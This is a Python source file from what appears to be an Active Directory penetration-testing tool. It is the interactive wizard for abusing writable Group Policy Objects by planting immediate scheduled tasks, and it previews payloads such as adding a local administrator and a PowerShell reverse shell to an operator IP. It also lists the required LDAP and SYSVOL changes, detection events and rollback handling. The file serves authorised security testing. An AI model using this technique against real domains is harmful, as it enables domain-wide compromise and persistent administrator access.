"""Premium CLI wizard for GPO Immediate Scheduled Task abuse.

Two top-level handlers, both invoked by the CLI shell:

* :func:`run_exploit_gpo_abuse` surfaces writable GPOs from the workspace
  attack graph (populated by the native LDAP collector), walks the operator
  through impact preview, payload selection, optional dry-run, execution
  and rollback choice.
* :func:`run_exploit_gpo_rollback` rolls back any pending ``gpo_*`` change
  registered in the workspace ledger.

The destructive logic lives in :mod:`adscan_internal.services.gpo_immediate_task_service`.
The discovery logic is now centralized in
:mod:`adscan_internal.services.collector.ldap_collector` (which emits
``GPO`` nodes plus ``GenericAll`` / ``GenericWrite`` / ``WriteDACL`` /
``WriteOwner`` ACL edges and ``GPLink`` edges into ``attack_graph.json``)
and surfaced through the thin filter
:mod:`adscan_internal.services.gpo_writable_filter`.

This file is the UX layer only, no SMB or LDAP I/O is performed here
beyond delegated calls into the exploitation service.
"""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from adscan_core.async_bridge import run_on_new_loop
from adscan_core.output._state import markup_object_label
from adscan_internal.services.ledger_guard import ledger_or_warn

import time
from pathlib import Path
from typing import Any

from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn
from rich.prompt import Confirm, IntPrompt, Prompt
from rich.table import Table

from adscan_core.rich_output import (
    print_error,
    print_info,
    print_info_debug,
    print_info_verbose,
    print_success,
    print_warning,
)
from adscan_core.theme import (
    COLOR_AMBER,
    COLOR_CRIMSON,
    COLOR_SAGE,
    COLOR_STEEL,
)
from adscan_internal import telemetry
from adscan_internal.rich_output import mark_sensitive
from adscan_internal.services.exploitation import ExploitationService
from adscan_internal.services.gpo_immediate_task_service import (
    GPOImmediateTaskResult,
    GPOPayload,
)
from adscan_internal import get_console
from adscan_internal.services.gpo_writable_filter import (
    WritableGPOCandidate,
    discover_writable_gpos,
)
from adscan_core.reporting.attack_step_reason_codes import ReasonCode
from adscan_core.rich_output import print_exception


_console = get_console()


# ---------------------------------------------------------------------------
# Helpers, credential and target resolution off the shell
# ---------------------------------------------------------------------------


def _resolve_active_credential(
    shell: Any, domain: str
) -> tuple[str, str, str, str] | None:
    """Return ``(domain, username, password, dc_ip)`` from the active shell.

    None if the shell does not carry a usable credential (caller aborts).
    """
    try:
        domains_data = getattr(shell, "domains_data", {}) or {}
        entry = domains_data.get(domain) if isinstance(domains_data, dict) else None
        if not isinstance(entry, dict):
            return None
        # Username and password from the SAME entry (pairing SSOT): shell.username
        # can name a principal of another domain, whose password this is not.
        from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
            resolve_principal_secret_pair,
        )

        username, password = resolve_principal_secret_pair(domains_data, domain=domain)
        dc_ip = (entry.get("pdc") or "").strip()
        if not (username and password and dc_ip):
            return None
        return domain, username, password, dc_ip
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return None


def _resolve_dc_fqdn(shell: Any, domain: str) -> str:
    """Resolve the DC FQDN for the GPO-abuse Kerberos SPN (CLAUDE.md FQDN rule).

    The GPO exploit binds with Kerberos, so the SPN host must be a real FQDN.
    Routes through the ``resolve_dc_fqdn`` SSOT, which promotes a short
    ``pdc_hostname`` to ``<host>.<domain>`` and adds the workspace inventory
    fallback. The caller keeps the separate ``dc_ip`` as the KDC-IP argument and
    as its own final fallback, so a bare IP is never fabricated as the SPN host
    here.
    """
    domains_data = getattr(shell, "domains_data", {}) or {}
    entry = domains_data.get(domain) if isinstance(domains_data, dict) else {}
    if not isinstance(entry, dict):
        return ""
    from adscan_internal.models.domain import (  # noqa: PLC0415
        resolve_dc_fqdn as _resolve_dc_fqdn_ssot,
    )

    return str(_resolve_dc_fqdn_ssot(entry, target_domain=domain) or "").strip()


def _resolve_workspace_dir(shell: Any) -> Path | None:
    """Return the active workspace dir as a :class:`Path`, or ``None``."""
    raw = getattr(shell, "current_workspace_dir", None)
    if not raw:
        return None
    try:
        path = Path(raw)
    except (TypeError, ValueError):
        return None
    return path if str(path).strip() else None


def _computer_netbios_name(node: dict[str, Any]) -> str:
    """The NetBIOS name of a computer node (sAMAccountName without ``$``)."""
    props = node.get("properties") if isinstance(node.get("properties"), dict) else {}
    sam = str(props.get("samaccountname") or node.get("samaccountname") or "").strip()
    if sam:
        return sam.rstrip("$")
    label = str(node.get("label") or node.get("name") or "").strip()
    label = label.split("@", 1)[0].split(".", 1)[0]
    return label.rstrip("$")


def _gpo_node_ids(nodes: dict[str, Any], gpo_object_id: str) -> set[str]:
    want = str(gpo_object_id or "").upper()
    return {
        nid
        for nid, node in nodes.items()
        if isinstance(node, dict)
        and str(node.get("kind")) == "GPO"
        and str((node.get("properties") or {}).get("objectid") or node.get("objectId") or "").upper()
        == want
    }


def _labels_match(left: str, right: str) -> bool:
    return bool(left) and str(left).strip().casefold() == str(right).strip().casefold()


def resolve_single_target_computer(
    shell: Any, domain: str, gpo_object_id: str, *, step_target_label: str = ""
) -> tuple[str, str] | None:
    """Return ``(netbios, dns)`` of the ONE computer to item-target for a GPO plant.

    Read from the GPO's ``GPOImmediateTask`` edges. A member computer is an
    edge's own target; a writable domain controller is named in the notes of the
    edge onto the domain's ``BUILTIN\\Administrators`` (``target_hosts``).

    With ``step_target_label`` (the step being executed), the computer is the one
    THAT step names: the member it targets, or the first domain controller of the
    Administrators edge. Without it (the control step on the GPO, the manual
    command), it is chosen by value: a domain controller first, else the highest
    Privilege Tier computer. Returns ``None`` when the GPO reaches no computer in
    the graph, so a caller never plants without an item-level target (the safety
    cornerstone).
    """
    from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
        load_attack_graph,
    )
    from adscan_internal.services.compromise_class import (  # noqa: PLC0415
        PrivilegeTier,
        node_stamped_privilege_tier,
    )
    from adscan_internal.services.gpo_refresh_window import (  # noqa: PLC0415
        reach_edge_computer_ids,
        target_is_domain_controller,
    )

    try:
        graph = load_attack_graph(shell, domain)
    except Exception as exc:  # noqa: BLE001 - no graph: cannot resolve a target
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return None
    nodes = graph.get("nodes") or {}
    gpo_ids = _gpo_node_ids(nodes, gpo_object_id)
    best_rank = -1  # DC=2, other direct-Tier-0=1, else 0
    best_id = ""
    step_id = ""
    for edge in graph.get("edges") or ():
        if not isinstance(edge, dict) or edge.get("relation") != "GPOImmediateTask":
            continue
        if str(edge.get("from") or "") not in gpo_ids:
            continue
        edge_target = nodes.get(str(edge.get("to") or ""))
        names_step = isinstance(edge_target, dict) and _labels_match(
            step_target_label, str(edge_target.get("label") or "")
        )
        for comp_id in reach_edge_computer_ids(edge):
            comp = nodes.get(comp_id)
            if not isinstance(comp, dict) or str(comp.get("kind") or "") != "Computer":
                continue
            if names_step and not step_id:
                step_id = comp_id
            tier = node_stamped_privilege_tier(comp)
            is_dc = target_is_domain_controller(comp)
            rank = 2 if is_dc else (1 if tier is PrivilegeTier.TIER0_DIRECT else 0)
            if rank > best_rank:
                best_rank, best_id = rank, comp_id
    chosen_id = step_id or best_id
    if not chosen_id:
        return None
    comp = nodes.get(chosen_id) or {}
    props = comp.get("properties") if isinstance(comp.get("properties"), dict) else {}
    dns = str(props.get("dnshostname") or "").strip()
    return _computer_netbios_name(comp), dns


def _resolve_target_computer_node_id(
    shell: Any, domain: str, gpo_object_id: str, filter_netbios: str, filter_dns: str
) -> tuple[str, bool]:
    """Return ``(node_id, is_dc)`` of the item-targeted computer, ``("", False)`` on miss.

    Re-resolves the chosen computer's graph node so the refresh-window derivation
    can read the GPOImmediateTask edges that reach it and whether it is a domain
    controller.
    """
    from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
        load_attack_graph,
    )
    from adscan_internal.services.gpo_refresh_window import (  # noqa: PLC0415
        reach_edge_computer_ids,
        target_is_domain_controller,
    )

    try:
        graph = load_attack_graph(shell, domain)
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return "", False
    nodes = graph.get("nodes") or {}
    gpo_ids = _gpo_node_ids(nodes, gpo_object_id)
    want_dns = str(filter_dns or "").strip().lower()
    want_nb = str(filter_netbios or "").strip().lower()
    for edge in graph.get("edges") or ():
        if not isinstance(edge, dict) or edge.get("relation") != "GPOImmediateTask":
            continue
        if str(edge.get("from") or "") not in gpo_ids:
            continue
        for node_id in reach_edge_computer_ids(edge):
            comp = nodes.get(node_id)
            if not isinstance(comp, dict):
                continue
            props = comp.get("properties") if isinstance(comp.get("properties"), dict) else {}
            dns = str(props.get("dnshostname") or "").strip().lower()
            nb = _computer_netbios_name(comp).strip().lower()
            if (want_dns and dns == want_dns) or (want_nb and nb == want_nb):
                return node_id, target_is_domain_controller(comp)
    return "", False


# ---------------------------------------------------------------------------
# Helpers, UI primitives
# ---------------------------------------------------------------------------


def _is_dc_or_root_som(som_dn: str, domain_dn: str) -> bool:
    s = (som_dn or "").casefold()
    if not s:
        return False
    if s == domain_dn.casefold():
        return True
    return "ou=domain controllers" in s


def _gpo_short_id(c: WritableGPOCandidate) -> str:
    """Return a short identifier for display when ``display_name`` is missing."""
    return c.display_name or c.gpo_object_id


def _classify_risk(c: WritableGPOCandidate, domain_dn: str) -> tuple[str, bool]:
    """Return ``(risk_label, touches_tier0)`` for a candidate."""
    touches_tier0 = c.touches_tier0 or any(
        _is_dc_or_root_som(s, domain_dn) for s in c.linked_soms
    )
    if touches_tier0:
        return "CRITICAL", True
    if len(c.linked_soms) >= 3 or len(c.affected_computers) >= 10:
        return "HIGH", False
    return "MEDIUM", False


def _build_results_table(
    candidates: tuple[WritableGPOCandidate, ...], domain_dn: str
) -> Table:
    table = Table(
        title="Writable GPOs",
        title_style=f"bold {COLOR_STEEL}",
        show_lines=False,
        header_style=f"bold {COLOR_STEEL}",
    )
    table.add_column("#", style="dim", width=3, justify="right")
    table.add_column("GPO", style="bold")
    table.add_column("Rights", style=COLOR_AMBER)
    table.add_column("Via", style=COLOR_STEEL)
    table.add_column("SOMs", justify="right")
    table.add_column("Hosts", justify="right")
    table.add_column("Tier 0", justify="center")
    table.add_column("Risk", style="bold")
    for idx, c in enumerate(candidates, start=1):
        risk, tier0 = _classify_risk(c, domain_dn)
        # Glyph + colour: NO_COLOR safe, the label still carries the meaning.
        risk_style = {
            "CRITICAL": f"[bold {COLOR_CRIMSON}]● CRITICAL[/bold {COLOR_CRIMSON}]",
            "HIGH": f"[bold {COLOR_AMBER}]▲ HIGH[/bold {COLOR_AMBER}]",
            "MEDIUM": f"[{COLOR_SAGE}]◆ MEDIUM[/{COLOR_SAGE}]",
        }[risk]
        via = ", ".join(c.via_principals[:2]) + (
            "..." if len(c.via_principals) > 2 else ""
        )
        tier0_cell = f"[bold {COLOR_CRIMSON}]✓[/bold {COLOR_CRIMSON}]" if tier0 else ""
        table.add_row(
            str(idx),
            _gpo_short_id(c),
            ", ".join(c.granted_rights),
            via or "-",
            str(len(c.linked_soms)),
            str(len(c.affected_computers)),
            tier0_cell,
            risk_style,
        )
    return table


def _impact_panel(c: WritableGPOCandidate, domain_dn: str) -> Panel:
    risk, tier0 = _classify_risk(c, domain_dn)
    soms_shown = list(c.linked_soms[:5])
    soms_extra = max(0, len(c.linked_soms) - 5)
    body_lines: list[str] = []
    body_lines.append(f"[bold]GPO:[/bold]       {_gpo_short_id(c)}")
    body_lines.append(f"[bold]GUID:[/bold]      {c.gpo_object_id}")
    body_lines.append(f"[bold]DN:[/bold]        {c.gpo_dn}")
    body_lines.append(f"[bold]Rights:[/bold]    {', '.join(c.granted_rights)}")
    body_lines.append(
        f"[bold]Affected:[/bold]  {len(c.affected_computers)} hosts, "
        f"{len(c.affected_users)} users"
    )
    body_lines.append("")
    body_lines.append("[bold]Linked SOMs[/bold]")
    if not soms_shown:
        body_lines.append("  [dim](not linked, no immediate impact)[/dim]")
    for som in soms_shown:
        if _is_dc_or_root_som(som, domain_dn):
            marker = f"[bold {COLOR_CRIMSON}]⚠[/bold {COLOR_CRIMSON}] "
        else:
            marker = "  "
        body_lines.append(f"  {marker}{som}")
    if soms_extra:
        body_lines.append(f"  ...+{soms_extra} more")
    body_lines.append("")
    body_lines.append(f"[bold]Risk:[/bold]      {risk}")
    if tier0:
        body_lines.append("")
        body_lines.append(
            f"[bold {COLOR_CRIMSON}]This GPO is linked to Domain Controllers. "
            f"A SYSVOL modification here will run on every DC at the next "
            f"refresh and effectively compromises the forest.[/bold {COLOR_CRIMSON}]"
        )
    if tier0:
        border = COLOR_CRIMSON
    elif risk == "HIGH":
        border = COLOR_AMBER
    else:
        border = COLOR_STEEL
    return Panel(
        "\n".join(body_lines),
        title="Impact preview",
        border_style=border,
    )


def _payload_command_preview(payload: GPOPayload) -> str:
    if payload.kind == "add_local_admin":
        u = payload.params.get("username", "")
        return f"net localgroup administrators {u} /add"
    if payload.kind == "reverse_shell_ps_b64":
        ip = payload.params.get("ip", "")
        port = payload.params.get("port", "")
        return f"powershell -Enc <reverse shell to {ip}:{port}>"
    if payload.kind == "raw_command":
        return str(payload.params.get("command", ""))
    return f"<{payload.kind}>"


def _print_gpo_preflight_warning(
    *,
    chosen: WritableGPOCandidate,
    payload: GPOPayload,
    tier0: bool,
) -> None:
    """Severity-matched OPSEC briefing rendered just before execution.

    Mirrors the pattern used in Backup Operators escalation: state what will
    be changed in AD, what the detection signals are, and what cleanup is
    automatic vs operator-driven.
    """
    border = COLOR_CRIMSON if tier0 else COLOR_AMBER
    title_label = "Tier 0 GPO abuse" if tier0 else "GPO abuse"
    lines = [
        "[bold]Planned AD changes[/bold]",
        f"  - Increment versionNumber on {chosen.gpo_dn} (Machine half).",
        "  - Merge ScheduledTasks CSE GUIDs into gPCMachineExtensionNames.",
        f"  - Write ScheduledTasks.xml under {chosen.gpc_path}.",
        "  - Bump gpt.ini Version to match the LDAP versionNumber.",
        "",
        "[bold]Payload that will run on every affected host[/bold]",
        f"  {_payload_command_preview(payload)}",
        "",
        "[bold]Detection signals[/bold]",
        "  ! Event 5136 on the PDC (directory object modified) with the GPO DN.",
        "  ! Event 4663 on SYSVOL writes for ScheduledTasks.xml and gpt.ini.",
        "  ! Task Scheduler event 106 / 200 on every host that applies the GPO.",
        "  ! MDI / MDE alerts on writable-GPO abuse patterns.",
        "",
        "[bold]Cleanup[/bold]",
        "  - Inline rollback or `exploit-gpo-rollback` reverts SYSVOL and LDAP.",
        "  - Deferred rollback runs at session-end if not invoked manually.",
    ]
    if tier0:
        lines.extend(
            [
                "",
                f"[bold {COLOR_CRIMSON}]Severe: this GPO applies to Domain "
                f"Controllers. Execution affects the forest root.[/bold {COLOR_CRIMSON}]",
            ]
        )
    _console.print(
        Panel(
            "\n".join(lines),
            title=f"[bold {border}]{title_label}, OPSEC briefing[/bold {border}]",
            border_style=border,
        )
    )


# ---------------------------------------------------------------------------
# Wizard, main entry point
# ---------------------------------------------------------------------------


def _filter_gpo_candidates_by_scan_policy(
    shell: Any, candidates: list[WritableGPOCandidate]
) -> tuple[list[WritableGPOCandidate], bool]:
    """Keep the GPOs whose granting rights include a policy-allowed technique.

    Returns ``(kept, refused)``; ``refused`` is True when the policy removed at
    least one candidate (each excluded right is refused once).
    """
    from adscan_internal.services.scan_policy_enforcement import (  # noqa: PLC0415
        policy_active,
        refuse_relation,
        relation_excluded,
    )

    if not policy_active(shell) or not candidates:
        return list(candidates), False
    kept: list[WritableGPOCandidate] = []
    refused = False
    for candidate in candidates:
        rights = tuple(candidate.granted_rights or ())
        if any(not relation_excluded(shell, right, target_kind="gpo") for right in rights):
            kept.append(candidate)
            continue
        refused = True
        for right in rights or ("genericwrite",):
            refuse_relation(
                shell,
                right,
                target_kind="gpo",
                surface="gpo_abuse",
                to_label=candidate.display_name or candidate.gpo_dn,
            )
    return kept, refused


def run_exploit_gpo_abuse(shell: Any) -> bool:
    """Entry point for ``exploit-gpo-abuse`` on the CLI shell.

    Returns True on a successful plant (rolled back or persisted by operator
    choice). Returns False on user-cancel or exploit failure. Never raises.
    """
    try:
        return _run_wizard(shell)
    except KeyboardInterrupt:
        print_warning("Cancelled by operator (Ctrl-C).")
        return False
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(f"GPO abuse wizard crashed: {exc}")
        return False


def _match_gpo_candidate(
    candidates: list[WritableGPOCandidate],
    *,
    target_dn: str | None,
    target_object_id: str | None,
    to_label: str,
    target_sam_or_label: str,
) -> WritableGPOCandidate | None:
    """Return the single candidate that matches the path-fixed GPO, or None.

    Matching precedence: distinguishedName (unambiguous) → objectId/GUID →
    display-name / label. The label fallback also matches the raw GUID so a
    node labelled with its ``{GUID}`` still resolves.
    """
    if not candidates:
        return None
    dn_cf = (target_dn or "").strip().casefold()
    if dn_cf:
        for c in candidates:
            if c.gpo_dn and c.gpo_dn.strip().casefold() == dn_cf:
                return c
    oid_up = (target_object_id or "").strip().upper()
    if oid_up:
        for c in candidates:
            if c.gpo_object_id and c.gpo_object_id.strip().upper() == oid_up:
                return c
    labels = {
        v.strip().casefold()
        for v in (to_label, target_sam_or_label)
        if v and v.strip()
    }
    if labels:
        for c in candidates:
            cand_labels: set[str] = set()
            if c.display_name:
                cand_labels.add(c.display_name.strip().casefold())
            if c.gpo_object_id:
                cand_labels.add(c.gpo_object_id.strip().casefold())
            if cand_labels & labels:
                return c
    return None


from dataclasses import dataclass as _dataclass  # noqa: E402
from dataclasses import field  # noqa: E402


@_dataclass
class _GpoStepPlantContext:
    """Everything the GPOImmediateTask executor needs, resolved once from a step."""

    target_domain: str
    exec_username: str
    exec_password: str
    auth_domain: str
    dc_ip: str
    dc_fqdn: str
    ledger: Any
    chosen: Any  # WritableGPOCandidate
    filter_netbios: str
    filter_dns: str
    target_ip: str  # the reachable IP of the item-targeted computer
    target_is_dc: bool = False
    target_node_id: str = ""
    target_reachable: bool = False
    window_detail: dict[str, Any] = field(default_factory=dict)


def _gpo_applies_to_wait_cap_seconds(shell: Any) -> float:
    """The blocking-wait cap in seconds, from the active scan policy.

    The cap is a scan-policy setting (default 20 minutes); a client chooses how
    long ADscan blocks for a planted change to apply. Monotonic durations.
    """
    from adscan_core.scan_policy.settings import (  # noqa: PLC0415
        gpo_applies_to_wait_cap_minutes,
    )

    return float(max(1, gpo_applies_to_wait_cap_minutes(shell))) * 60.0


def _probe_member_target_reachable(
    shell: Any, target_ip: str, domain: str, target_hostname: str
) -> bool:
    """Whether a MEMBER target answers SMB from this vantage (live, best-effort).

    The GPOImmediateTask confirmation and the revert-time check authenticate to the
    target over SMB, so an unreachable member means ADscan cannot verify a change
    and must not plant one. Best-effort: a probe error reads as unreachable
    (conservative: never plant a change we may not be able to verify).
    """
    host = str(target_ip or target_hostname or "").strip()
    if not host:
        return False
    try:
        from adscan_core.async_bridge import run_on_new_loop  # noqa: PLC0415
        from adscan_internal.services.network_probe_service import (  # noqa: PLC0415
            tcp_probe,
        )

        result = run_on_new_loop(tcp_probe(host, 445, timeout=3.0))
        return str(getattr(result, "status", "")) == "open"
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return False


def _derive_target_refresh_window(shell: Any, domain: str, node_id: str, is_dc: bool):
    """The target's effective refresh window (one SSOT), or the OS default."""
    from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
        load_attack_graph,
    )
    from adscan_internal.services.gpo_refresh_window import (  # noqa: PLC0415
        applicable_gpos_from_graph,
        derive_refresh_window,
    )

    applicable: list[Any] = []
    if node_id:
        try:
            graph = load_attack_graph(shell, domain)
            applicable = applicable_gpos_from_graph(graph, node_id)
        except Exception as exc:  # noqa: BLE001
            print_exception(exception=exc)
            applicable = []
    return derive_refresh_window(is_dc=is_dc, applicable=applicable)


def _gpo_applies_to_failed(reason: str):
    """A both-steps-failed GpoAppliesToResult carrying an honest cause."""
    from adscan_internal.services.exploitation.gpo_applies_to import (  # noqa: PLC0415
        GpoAppliesToResult,
    )

    return GpoAppliesToResult(
        control_step_status="failed",
        reach_step_status="failed",
        plant_written=False,
        account_observed=False,
        reason=reason,
    )


def _resolve_target_connect_address(
    shell: Any, *, filter_dns: str, filter_netbios: str, domain: str
) -> str:
    """Return the reachable IP of the GPO target, or its name when unresolved.

    ``resolve_host_address`` returns a :class:`HostAddress` record, never a
    string: the address is its ``resolved_ip``. Using the record itself as the
    address made every later ``.strip()`` on it raise.
    """
    from adscan_internal.services.host_address_resolver import (  # noqa: PLC0415
        resolve_host_address,
    )

    host = filter_dns or filter_netbios
    try:
        address = resolve_host_address(shell, host=host, domain=domain)
        resolved_ip = str(getattr(address, "resolved_ip", None) or "").strip()
        if resolved_ip:
            return resolved_ip
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    return host


def _resolve_gpo_step_plant_context(
    shell: Any,
    context: Any,
    *,
    target_dn: str | None,
    target_object_id: str | None,
) -> _GpoStepPlantContext | None:
    """Resolve the GPO, the single target computer and its reachable IP for a step.

    Shares the writable-GPO discovery, candidate match and single-target
    resolution the control-step handler uses (the module helpers), and adds the
    target computer's reachable IP so the confirm step can authenticate to it.
    Returns ``None`` (after reporting the precise cause) when the step cannot be
    set up.
    """
    target_domain = (
        getattr(context, "target_domain", "")
        or getattr(context, "domain", "")
        or ""
    ).strip()
    exec_username = (getattr(context, "exec_username", "") or "").strip()
    exec_password = getattr(context, "exec_password", "") or ""
    auth_domain = (getattr(context, "domain", "") or target_domain).strip()
    if not (target_domain and exec_username and exec_password):
        print_error(
            "GPO step: incomplete execution context (domain / user / credential missing)."
        )
        return None

    workspace_dir = _resolve_workspace_dir(shell)
    if workspace_dir is None:
        print_error(
            "GPO step: no active workspace to read writable-GPO findings from. "
            "Run the LDAP collector against this domain first."
        )
        return None

    ledger = ledger_or_warn(shell)
    if ledger is None:
        print_error(
            "GPO step: no environment_change_ledger on the session; refusing to "
            "plant a change that cannot be recorded for rollback."
        )
        return None

    from adscan_internal.models.domain import resolve_dc_ip  # noqa: PLC0415

    domains_data = getattr(shell, "domains_data", {}) or {}
    entry = domains_data.get(target_domain) if isinstance(domains_data, dict) else None
    dc_ip = (resolve_dc_ip(entry) if isinstance(entry, dict) else None) or ""
    if not dc_ip:
        print_error(
            f"GPO step: could not resolve a DC IP for {mark_sensitive(target_domain, 'domain')}."
        )
        return None
    dc_fqdn = _resolve_dc_fqdn(shell, target_domain) or dc_ip

    try:
        candidates = run_on_new_loop(
            discover_writable_gpos(
                workspace_dir=workspace_dir,
                domain=target_domain,
                principal=exec_username,
                include_unlinked=True,
            )
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_error(f"GPO step: writable-GPO discovery failed: {exc}")
        return None

    # For the control step the GPO is the TARGET (to_label); for the GPOImmediateTask
    # step the GPO is the SOURCE (from_label). Match on either so one resolver
    # serves both.
    chosen = _match_gpo_candidate(
        candidates,
        target_dn=target_dn,
        target_object_id=target_object_id,
        to_label=getattr(context, "to_label", "") or "",
        target_sam_or_label=getattr(context, "target_sam_or_label", "") or "",
    ) or _match_gpo_candidate(
        candidates,
        target_dn=target_dn,
        target_object_id=target_object_id,
        to_label=getattr(context, "from_label", "") or "",
        target_sam_or_label=getattr(context, "from_label", "") or "",
    )
    if chosen is None or not chosen.gpc_path:
        print_warning(
            "GPO step: the target GPO is not resolvable as writable (or has no "
            "SYSVOL path) from the current principal; cannot plant."
        )
        return None

    # The GPOImmediateTask step names its own target (a member computer, or the
    # domain's Administrators for a domain controller); the control step on the
    # GPO names the GPO, which matches no reach edge and falls back to the
    # by-value choice.
    target = resolve_single_target_computer(
        shell,
        target_domain,
        chosen.gpo_object_id,
        step_target_label=getattr(context, "step_target_label", "") or "",
    )
    if target is None:
        print_warning(
            "GPO step: the writable GPO reaches no computer in the attack graph, "
            "so there is no single computer to item-target the task to."
        )
        return None
    filter_netbios, filter_dns = target

    # The confirm step authenticates to the target host, so resolve its reachable
    # IP (multi-homed aware); keep the FQDN as the Kerberos SPN / remoteName.
    target_ip = _resolve_target_connect_address(
        shell, filter_dns=filter_dns, filter_netbios=filter_netbios, domain=target_domain
    )

    # Resolve the target's graph node + DC-ness, derive its effective Group
    # Policy refresh window from the GPOs that apply to it (one SSOT), and probe
    # its reachability for a MEMBER target (a DC is confirmed via the directory).
    node_id, target_is_dc = _resolve_target_computer_node_id(
        shell, target_domain, chosen.gpo_object_id, filter_netbios, filter_dns
    )
    target_reachable = True if target_is_dc else _probe_member_target_reachable(
        shell, target_ip, target_domain, filter_dns
    )

    return _GpoStepPlantContext(
        target_domain=target_domain,
        exec_username=exec_username,
        exec_password=exec_password,
        auth_domain=auth_domain,
        dc_ip=dc_ip,
        dc_fqdn=dc_fqdn,
        ledger=ledger,
        chosen=chosen,
        filter_netbios=filter_netbios,
        filter_dns=filter_dns,
        target_ip=target_ip,
        target_is_dc=target_is_dc,
        target_node_id=node_id,
        target_reachable=target_reachable,
    )


#: Service a member's created LOCAL administrator is stored under: it was
#: confirmed by an SMB logon to the host and is used there by the next step.
_CREATED_LOCAL_ADMIN_SERVICE = "smb"


def _created_account_store_host(ctx: "_GpoStepPlantContext") -> str:
    """The host key a member's created local administrator is stored under.

    The same identifier the step reports as its target (and the executor
    declares on the carried credential): the DNS name, else the address.
    """
    return str(ctx.filter_dns or ctx.target_ip or ctx.filter_netbios or "")


def _store_gpo_local_admin_credential(
    shell: Any, ctx: "_GpoStepPlantContext", username: str, password: str
) -> None:
    """Store the created administrator's credential in the store its scope names.

    On a domain controller the payload's "local" account is a DOMAIN account in
    BUILTIN\\Administrators of the domain (a DC has no local SAM), so it is a
    domain credential. On a member it exists only in that host's SAM, so it is a
    LOCAL credential, ``local_credentials[host][smb]`` (CLAUDE.md § Credential
    storage): filed as a domain credential it would be offered for a domain
    logon of an account the domain does not have. The step already proved it
    with a logon to the host, so it is stored as verified, with no reuse sweep
    of an account ADscan itself created. Its provenance is
    ``adscan_provisioned``, never a recovered client credential. Best-effort.
    """
    from adscan_core.credential_origins import (  # noqa: PLC0415
        ORIGIN_ADSCAN_PROVISIONED,
    )

    add_credential = getattr(shell, "add_credential", None)
    if not callable(add_credential):
        return
    try:
        if ctx.target_is_dc:
            add_credential(
                ctx.target_domain,
                username,
                password,
                credential_origin=ORIGIN_ADSCAN_PROVISIONED,
            )
            return
        add_credential(
            ctx.target_domain,
            username,
            password,
            host=_created_account_store_host(ctx),
            service=_CREATED_LOCAL_ADMIN_SERVICE,
            skip_hash_cracking=True,
            local_credential_prevalidated=True,
            prompt_local_reuse_after=False,
            credential_origin=ORIGIN_ADSCAN_PROVISIONED,
        )
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)


#: Ledger change kind of the administrator account the plant's payload creates.
_CREATED_ACCOUNT_CHANGE_KIND = "user_created"


def _created_account_target(ctx: "_GpoStepPlantContext") -> tuple[str, str]:
    """``(scope, host)`` of the created account: domain on a DC, local on a member."""
    if ctx.target_is_dc:
        return "domain", ""
    return "local", (ctx.target_ip or ctx.filter_dns or ctx.filter_netbios)


def _record_account_observed_at(ctx: "_GpoStepPlantContext", change_id: str) -> None:
    """Stamp when the created administrator was first observed on the target.

    The entry's ``registered_at`` is when ADscan planted the change (write-ahead)
    and ``reverted_at`` / ``verified_at`` when it was deleted and re-read; this
    adds the moment the account was seen to exist, so the cleanup record carries
    the account's whole lifetime. Never raises.
    """
    if not change_id:
        return
    try:
        from datetime import UTC, datetime  # noqa: PLC0415

        ctx.ledger.update_detail(
            change_id,
            account_observed_at=datetime.now(UTC).replace(microsecond=0).isoformat(),
        )
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)


def _register_created_account_change(ctx: "_GpoStepPlantContext", created_user: str) -> str:
    """Write-ahead ledger entry for the administrator the payload will create.

    Recorded the moment the plant lands (before any wait) with the native removal
    command as its floor (``mark_revert_scheduled``), so a session that dies
    before the revert leaves a complete, actionable entry. Returns the change id,
    ``""`` when the ledger refused it. Never raises.
    """
    from adscan_internal.services.exploitation.gpo_applies_to import (  # noqa: PLC0415
        created_account_removal,
    )

    scope, _host = _created_account_target(ctx)
    host_label = ctx.filter_dns or ctx.target_ip or ctx.filter_netbios
    instructions, object_label = created_account_removal(
        created_user, host=host_label, target_is_dc=ctx.target_is_dc
    )
    try:
        cid = ctx.ledger.register_change(
            kind=_CREATED_ACCOUNT_CHANGE_KIND,
            domain=ctx.target_domain,
            target=object_label,
            detail={
                "username": created_user,
                "host": host_label,
                "scope": scope,
                "created_by": "gpo_immediate_task_payload",
            },
            method="gpo_applies_to",
        )
        ctx.ledger.mark_revert_scheduled(
            cid,
            remediation_command=instructions,
            remediation_object_dn=object_label,
            reverted_by="the cleanup account",
        )
        return str(cid or "")
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return ""


def _revert_created_account(
    shell: Any,
    ctx: "_GpoStepPlantContext",
    *,
    created_user: str,
    created_pwd: str,
    change_id: str,
    observed: bool,
    found_at_cleanup: dict[str, Any] | None = None,
) -> bool:
    """Delete the administrator the payload created, through an account that can.

    The account is removed BY NAME whether or not the wait ever saw it: an
    account the policy created while ADscan was not looking is still ADscan's
    change. ``found_at_cleanup`` (optional) gets ``found=True`` when an account
    that was never observed turned out to exist at the delete.

    Uses the shared revert precedence (``run_revert_with_precedence``: the client
    cleanup account, then a verified privileged credential) over the shared
    minted-account transport (``delete_minted_account_as``: on a DC a DOMAIN
    account, LDAP delete with a SAMR fallback on a DC; on a member a LOCAL
    account, SAMR on the host). Each attempt deletes AND re-reads, so a confirmed
    revert is the live proof that the account could do it. The acting principal,
    which only holds the GPO write right and does not administer the target, is
    never used. On a DC the created domain account is also offered as the last
    resort (it sits in BUILTIN\\Administrators once applied).

    Ledger: when the account was observed, the precedence settles the entry
    (``reverted_confirmed`` or ``manual_required`` with the native command). When
    it was never observed: an account the delete FOUND and removed settles
